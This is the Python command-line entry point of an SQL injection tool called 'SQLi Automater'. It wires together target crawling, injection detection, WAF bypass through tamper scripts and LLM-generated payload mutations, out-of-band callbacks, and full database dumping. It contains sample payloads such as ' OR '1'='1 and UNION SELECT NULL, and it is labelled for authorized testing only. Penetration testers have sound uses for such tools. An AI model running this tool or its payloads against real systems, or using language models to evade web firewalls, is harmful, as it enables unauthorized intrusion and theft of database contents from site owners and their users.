#!/usr/bin/env python3
"""SQLi Automater — Advanced SQL Injection Testing Tool. For authorized testing only."""

import sys
import time
import argparse

from .detection.detector import Detector
from .utils.output import Output


def parse_args():
    parser = argparse.ArgumentParser(
        description='SQLi Automater - Advanced SQL Injection Testing Tool',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  %(prog)s -u "http://target.com/page?id=1"
  %(prog)s -r burp_request.txt
  %(prog)s -u "http://target.com/page?id=1" --dump --dbs
  %(prog)s -u "http://target.com/page?id=1" --technique T --level 2
  %(prog)s -u "http://target.com/page?id=1" --tamper space2comment,randomcase
  %(prog)s -u "http://target.com/page?id=1" --ai-bypass --waf-name cloudflare
  %(prog)s -u "http://target.com/page?id=1" --oob --oob-domain oast.pro
  %(prog)s -u "http://target.com/page?id=1" --headless
  %(prog)s -u "http://target.com/page" --data '{"id":1}' --json

For authorized security testing only.
        """
    )

    # ── Target ────────────────────────────────────────────────────────────────
    target = parser.add_argument_group('Target')
    target.add_argument('-u', '--url', help='Target URL')
    target.add_argument('-r', '--request-file',
                        help='Burp Suite / raw HTTP request file (.txt)')
    target.add_argument('--method', default='GET', choices=['GET', 'POST', 'PUT', 'DELETE'])
    target.add_argument('--data', help='POST data (form-encoded, JSON, or GraphQL)')
    target.add_argument('--json', action='store_true', help='Treat body as JSON')
    target.add_argument('--graphql', action='store_true', help='Treat body as GraphQL')

    # ── Request ───────────────────────────────────────────────────────────────
    req = parser.add_argument_group('Request')
    req.add_argument('--cookie')
    req.add_argument('--headers', help='Extra headers e.g. "X-Foo: bar"')
    req.add_argument('--user-agent')
    req.add_argument('--referer')
    req.add_argument('--proxy', help='http://127.0.0.1:8080')
    req.add_argument('--timeout', type=int, default=30)
    req.add_argument('--delay', type=float, default=0)
    req.add_argument('--retries', type=int, default=3)

    # ── Detection ─────────────────────────────────────────────────────────────
    det = parser.add_argument_group('Detection')
    det.add_argument('--level', type=int, default=1, choices=[1, 2, 3])
    det.add_argument('--risk',  type=int, default=1, choices=[1, 2, 3])
    det.add_argument('--technique', default='BEUST',
                     help='B=Boolean E=Error U=Union S=Stacked T=Time O=OOB')
    det.add_argument('--dbms', choices=['mysql', 'postgresql', 'mssql', 'oracle', 'sqlite'])
    det.add_argument('--skip-waf', action='store_true')
    det.add_argument('--stat-time', action='store_true',
                     help='Use statistical time-based detection (more accurate)')

    # ── Extraction ────────────────────────────────────────────────────────────
    ext = parser.add_argument_group('Extraction (data dump)')
    ext.add_argument('--dump', action='store_true', help='Dump data after detection')
    ext.add_argument('--dbs', action='store_true', help='Enumerate databases')
    ext.add_argument('--tables', action='store_true', help='Enumerate tables')
    ext.add_argument('--columns', action='store_true', help='Enumerate columns')
    ext.add_argument('-D', '--database', help='Target database for extraction')
    ext.add_argument('-T', '--table', help='Target table for extraction')
    ext.add_argument('--dump-all', action='store_true', help='Dump all tables')
    ext.add_argument('--row-limit', type=int, default=100,
                     help='Max rows to extract per table (default: 100)')

    # ── Tamper / WAF Bypass ───────────────────────────────────────────────────
    bypass = parser.add_argument_group('WAF Bypass')
    bypass.add_argument('--tamper', help='Tamper scripts, comma-separated')
    bypass.add_argument('--list-tampers', action='store_true', help='List all tamper scripts')
    bypass.add_argument('--ai-bypass', action='store_true',
                        help='AI-powered WAF bypass (requires Ollama or OpenAI key)')
    bypass.add_argument('--ai-provider', default='ollama',
                        choices=['ollama', 'openai', 'openai-compat'],
                        help='LLM provider for AI bypass')
    bypass.add_argument('--ai-model', default='llama3', help='LLM model name')
    bypass.add_argument('--ai-url', default='http://localhost:11434',
                        help='LLM API base URL')
    bypass.add_argument('--ai-key', help='API key (OpenAI)')
    bypass.add_argument('--waf-name', help='Force WAF name for bypass strategy')

    # ── OOB ───────────────────────────────────────────────────────────────────
    oob = parser.add_argument_group('Out-of-Band')
    oob.add_argument('--oob', action='store_true', help='Enable OOB injection testing')
    oob.add_argument('--oob-domain', help='Custom OOB callback domain (default: interactsh)')

    # ── Spider / Crawl ────────────────────────────────────────────────────────
    spider = parser.add_argument_group('Spider / Crawl')
    spider.add_argument('--crawl', action='store_true',
                        help='Spider the host first, extract all params, then test each one')
    spider.add_argument('--crawl-depth', type=int, default=3,
                        help='Crawl depth (default: 3)')
    spider.add_argument('--crawl-delay', type=float, default=1.0,
                        help='Delay between crawl requests in seconds (default: 1.0)')
    spider.add_argument('--crawl-max-pages', type=int, default=100,
                        help='Max pages to crawl (default: 100)')
    spider.add_argument('--crawl-only', action='store_true',
                        help='Only crawl and list params, do not test for SQLi')
    spider.add_argument('--include-subdomains', action='store_true',
                        help='Include subdomains during crawl')

    # ── Headless ──────────────────────────────────────────────────────────────
    hl = parser.add_argument_group('Headless Browser')
    hl.add_argument('--headless', action='store_true',
                    help='Use headless browser to extract JS-rendered params')

    # ── Output ────────────────────────────────────────────────────────────────
    out = parser.add_argument_group('Output')
    out.add_argument('-v', '--verbose', action='count', default=1)
    out.add_argument('--quiet', action='store_true')
    out.add_argument('--no-color', action='store_true')
    out.add_argument('-o', '--output', help='Save report (JSON/TXT/HTML based on --format)')
    out.add_argument('--format', choices=['json', 'txt', 'html'], default='html')

    # ── Misc ──────────────────────────────────────────────────────────────────
    misc = parser.add_argument_group('Misc')
    misc.add_argument('--batch', action='store_true')
    misc.add_argument('--threads', type=int, default=1)

    return parser.parse_args()


def _parse_headers(s):
    h = {}
    if s:
        for item in s.split(';'):
            if ':' in item:
                k, v = item.split(':', 1)
                h[k.strip()] = v.strip()
    return h


def main():
    args = parse_args()

    # -- list tampers shortcut --
    if args.list_tampers:
        from .tampers import list_all, describe
        desc = describe()
        print(f"\n{'NAME':<35} DESCRIPTION")
        print('-' * 70)
        for name in list_all():
            print(f"  {name:<33} {desc.get(name, '')}")
        print(f"\nTotal: {len(list_all())} tamper scripts\n")
        return 0

    # -- Burp request file import --
    if args.request_file:
        from .utils.burp_parser import BurpRequestParser
        parsed = BurpRequestParser().parse_file(args.request_file)
        args.url         = parsed['url']
        args.method      = parsed['method']
        args.data        = parsed['data']
        args.cookie      = parsed.get('cookies')
        extra_headers    = parsed.get('headers', {})
        if not hasattr(args, 'headers') or not args.headers:
            args.headers = '; '.join(f"{k}: {v}" for k, v in extra_headers.items())
    elif not args.url:
        print("[-] Error: -u/--url or -r/--request-file required")
        return 1

    verbose = 0 if args.quiet else args.verbose
    output  = Output(verbose=verbose, no_color=args.no_color)

    if not args.quiet:
        output.banner()

    output.info(f"Target: {args.url}")
    output.info(f"Method: {args.method}")

    headers = _parse_headers(args.headers)
    if args.user_agent: headers['User-Agent'] = args.user_agent
    if args.referer:    headers['Referer']    = args.referer

    # -- Headless param extraction --
    if args.headless:
        output.info("Running headless browser param extraction ...")
        from .core.headless import HeadlessParamExtractor
        extractor = HeadlessParamExtractor(proxy=args.proxy, verbose=verbose)
        extracted = extractor.extract_params(args.url)
        injectables = extractor.get_all_injectable(extracted)
        output.success(f"Found {len(injectables)} injectable params via headless browser")
        for p in injectables:
            output.info(f"  [{p['source']}] {p['param']} @ {p['url']}")

    # -- Spider / Crawl mode --
    if args.crawl or args.crawl_only:
        from .core.spider import Spider

        output.info(f"Spidering host: {args.url}")
        output.info(f"Depth={args.crawl_depth} | Delay={args.crawl_delay}s | "
                    f"MaxPages={args.crawl_max_pages}")

        spider = Spider(
            base_url          = args.url,
            delay             = args.crawl_delay,
            depth             = args.crawl_depth,
            max_pages         = args.crawl_max_pages,
            cookies           = args.cookie,
            headers           = headers,
            proxy             = args.proxy,
            timeout           = args.timeout,
            verbose           = verbose,
            include_subdomains= args.include_subdomains,
        )

        crawl_result = spider.crawl()
        Spider.print_results(crawl_result)

        if args.crawl_only:
            return 0

        if not crawl_result.params_found:
            output.warning("No injectable parameters found during crawl")
            return 1

        output.info(f"Found {len(crawl_result.params_found)} parameter(s) — testing one by one...")
        output.info("─" * 50)

        all_findings = []
        import time as _time

        for idx, param in enumerate(crawl_result.params_found, 1):
            output.info(f"[{idx}/{len(crawl_result.params_found)}] "
                        f"Testing {param.method}:{param.param} @ {param.url[:60]}")

            # Build URL with param for GET, or data for POST
            test_url  = param.url
            test_data = None
            test_meth = param.method

            if param.method == 'POST':
                test_data = f"{param.param}={param.param_value}"
                test_url  = param.form_action or param.url

            try:
                det = Detector(
                    url       = test_url,
                    method    = test_meth,
                    data      = test_data,
                    cookies   = args.cookie,
                    headers   = headers,
                    proxy     = args.proxy,
                    timeout   = args.timeout,
                    delay     = 0,
                    level     = args.level,
                    risk      = args.risk,
                    techniques= args.technique,
                    dbms      = args.dbms,
                    threads   = 3,
                    verbose   = 0,
                    tampers   = [t.strip() for t in args.tamper.split(',')] if args.tamper else []
                )

                findings = det.detect_vulnerabilities()

                if findings:
                    for f in findings:
                        output.success(
                            f"  VULNERABLE! {param.param} → {f.vuln_type.value} "
                            f"| payload: {f.payload[:50]}"
                        )
                        all_findings.append({
                            'parameter': f"{param.method}:{param.param}",
                            'url':       test_url,
                            'technique': f.vuln_type.value,
                            'payload':   f.payload,
                            'dbms':      f.dbms,
                            'confidence': f.confidence,
                            'details':   f.details,
                        })
                else:
                    if verbose >= 2:
                        output.info(f"  Not vulnerable")

            except Exception as e:
                if verbose >= 2:
                    output.info(f"  Error: {e}")

            # Respectful delay between targets
            _time.sleep(args.crawl_delay)

        output.info("─" * 50)

        if all_findings:
            output.success(f"Total vulnerable params: {len(all_findings)}")
            for f in all_findings:
                output.found_vuln(
                    param=f['parameter'],
                    technique=f['technique'],
                    dbms=f.get('dbms'),
                    payload=f['payload'],
                    details=f.get('details', {})
                )

            # Save report
            if args.output:
                scan_results = {
                    'url': args.url,
                    'method': 'CRAWL',
                    'waf_detected': None,
                    'dbms_detected': None,
                    'findings': all_findings,
                    'requests_made': len(crawl_result.params_found),
                    'scan_time': _time.strftime('%Y-%m-%dT%H:%M:%S'),
                    'pages_crawled': crawl_result.pages_visited,
                }
                if args.format == 'html':
                    from .utils.html_report import generate_html_report
                    path = args.output if args.output.endswith('.html') else args.output + '.html'
                    generate_html_report(scan_results, path)
                    output.success(f"HTML report saved: {path}")
                else:
                    import json
                    with open(args.output, 'w') as fh:
                        json.dump(scan_results, fh, indent=2, default=str)
                    output.success(f"Report saved: {args.output}")
        else:
            output.warning("No SQL injection vulnerabilities found during crawl")

        return 0 if all_findings else 1

    start_time = time.time()

    # -- JSON / GraphQL body type --
    content_type = None
    if args.json:
        content_type = 'application/json'
    elif args.graphql:
        content_type = 'application/json'
        output.info("GraphQL mode enabled")

    detector = Detector(
        url=args.url,
        method=args.method,
        data=args.data,
        cookies=args.cookie,
        headers=headers,
        proxy=args.proxy,
        timeout=args.timeout,
        delay=args.delay,
        level=args.level,
        risk=args.risk,
        techniques=args.technique,
        dbms=args.dbms,
        threads=args.threads,
        verbose=verbose
    )

    # -- WAF detection --
    if not args.skip_waf:
        output.info("Checking for WAF ...")
        has_waf, waf_name = detector.check_waf()
        if has_waf:
            output.warning(f"WAF detected: {waf_name}")
            if args.ai_bypass:
                output.info(f"AI bypass enabled (provider={args.ai_provider}, model={args.ai_model})")
        else:
            output.success("No WAF detected")
        waf_detected = waf_name
    else:
        waf_detected = args.waf_name

    # -- Statistical time detection --
    findings = []
    if args.stat_time or 'T' in args.technique.upper():
        output.info("Running statistical time-based detection ...")
        from .detection.time_stats import StatisticalTimeDetector
        stat_detector = StatisticalTimeDetector(
            requester=detector.requester,
            injector=detector.injector,
            target_dbms=args.dbms,
            verbose=verbose
        )
        detector._get_baseline()
        for point in detector.injector.get_injection_points():
            result = stat_detector.detect(point)
            if result:
                from .detection.detector import Finding, VulnType
                findings.append(Finding(
                    injection_point=point,
                    vuln_type=VulnType.TIME_BLIND,
                    payload=result['payload'],
                    dbms=result['dbms'],
                    confidence=min(1.0, result['z_score'] / 10),
                    details=result
                ))
                output.success(f"Time-based blind confirmed: {result['payload'][:60]} "
                               f"(z={result['z_score']:.1f})")

    # -- AI bypass loop --
    if args.ai_bypass and not findings:
        output.info("Trying AI-powered WAF bypass mutations ...")
        from .core.ai_bypass import AIWAFBypass
        ai = AIWAFBypass(provider=args.ai_provider, model=args.ai_model,
                         api_url=args.ai_url, api_key=args.ai_key, verbose=verbose)
        test_payloads = ["' OR '1'='1", "' AND 1=1-- -", "' UNION SELECT NULL-- -"]
        for base_payload in test_payloads:
            mutated = ai.mutate(base_payload, waf_detected, n=5)
            output.info(f"Generated {len(mutated)} AI mutations for: {base_payload[:40]}")
            for m in mutated[:3]:
                output.info(f"  → {m}")

    # -- Main detection --
    if not findings:
        output.info(f"Testing for SQL injection ... (techniques: {args.technique})")

        if args.tamper:
            output.info(f"Tamper scripts: {args.tamper}")

        findings = detector.detect_vulnerabilities()

    if findings:
        output.success(f"Found {len(findings)} vulnerability(ies)!")
        for f in findings:
            output.found_vuln(
                param=str(f.injection_point),
                technique=f.vuln_type.value,
                dbms=f.dbms,
                payload=f.payload,
                details=f.details
            )
    else:
        output.warning("No SQL injection vulnerabilities detected")
        output.info("Try: --level 2, different --technique, or --tamper scripts")
        return 1

    # -- OOB testing --
    oob_result = None
    if args.oob and findings:
        output.info("Running OOB injection tests ...")
        from .core.oob import OOBTester
        oob = OOBTester(requester=detector.requester,
                        injector=detector.injector, verbose=verbose)
        if args.oob_domain:
            oob.use_custom_domain(args.oob_domain)
        else:
            oob.setup()
        oob_result = oob.test(findings[0].injection_point, detector.detected_dbms or 'mysql')
        if oob_result:
            output.success(f"OOB callback received! Domain: {oob_result.get('domain')}")

    # -- Data extraction --
    extraction_result = None
    if findings and (args.dump or args.dbs or args.tables or args.columns or args.dump_all):
        output.info("Starting data extraction ...")
        from .core.extractor import Extractor

        first = findings[0]
        # Determine best extraction technique
        ext_technique = 'U' if 'union' in first.vuln_type.value.lower() else \
                        'E' if 'error' in first.vuln_type.value.lower() else \
                        'T' if 'time' in first.vuln_type.value.lower() else 'B'

        ext = Extractor(
            requester=detector.requester,
            injector=detector.injector,
            point=first.injection_point,
            dbms=detector.detected_dbms or args.dbms or 'mysql',
            technique=ext_technique,
            union_cols=first.details.get('column_count'),
            verbose=verbose,
            progress_cb=output.info
        )

        if args.dbs and not args.dump:
            info = ext.extract_info()
            output.success(f"DB: {info['current_db']}  User: {info['current_user']}  Ver: {info['version']}")
        else:
            extraction_result = ext.extract_all(
                target_db=args.database,
                target_table=args.table,
                dump_data=args.dump or args.dump_all,
                row_limit=args.row_limit
            )
            output.success(f"Databases found: {extraction_result.databases}")

    # -- Report --
    elapsed = time.time() - start_time
    output.summary()

    if args.output:
        results_dict = detector.get_results()
        results_dict['findings'] = [
            {'parameter': str(f.injection_point), 'technique': f.vuln_type.value,
             'dbms': f.dbms, 'payload': f.payload, 'confidence': f.confidence,
             'details': f.details}
            for f in findings
        ]
        results_dict['scan_time'] = time.strftime('%Y-%m-%dT%H:%M:%S')
        if extraction_result:
            results_dict['extraction'] = extraction_result.__dict__
        if oob_result:
            results_dict['oob'] = oob_result

        if args.format == 'html':
            from .utils.html_report import generate_html_report
            path = args.output if args.output.endswith('.html') else args.output + '.html'
            generate_html_report(results_dict, path)
            output.success(f"HTML report saved: {path}")
        elif args.format == 'json':
            import json
            with open(args.output, 'w') as fh:
                json.dump(results_dict, fh, indent=2, default=str)
            output.success(f"JSON report saved: {args.output}")
        else:
            with open(args.output, 'w') as fh:
                for f in findings:
                    fh.write(f"[{f.vuln_type.value}] {f.injection_point} | {f.payload}\n")
            output.success(f"Report saved: {args.output}")

    return 0


def run():
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\n[!] Interrupted")
        sys.exit(130)
    except Exception as e:
        print(f"[-] Error: {e}")
        sys.exit(1)


if __name__ == '__main__':
    run()
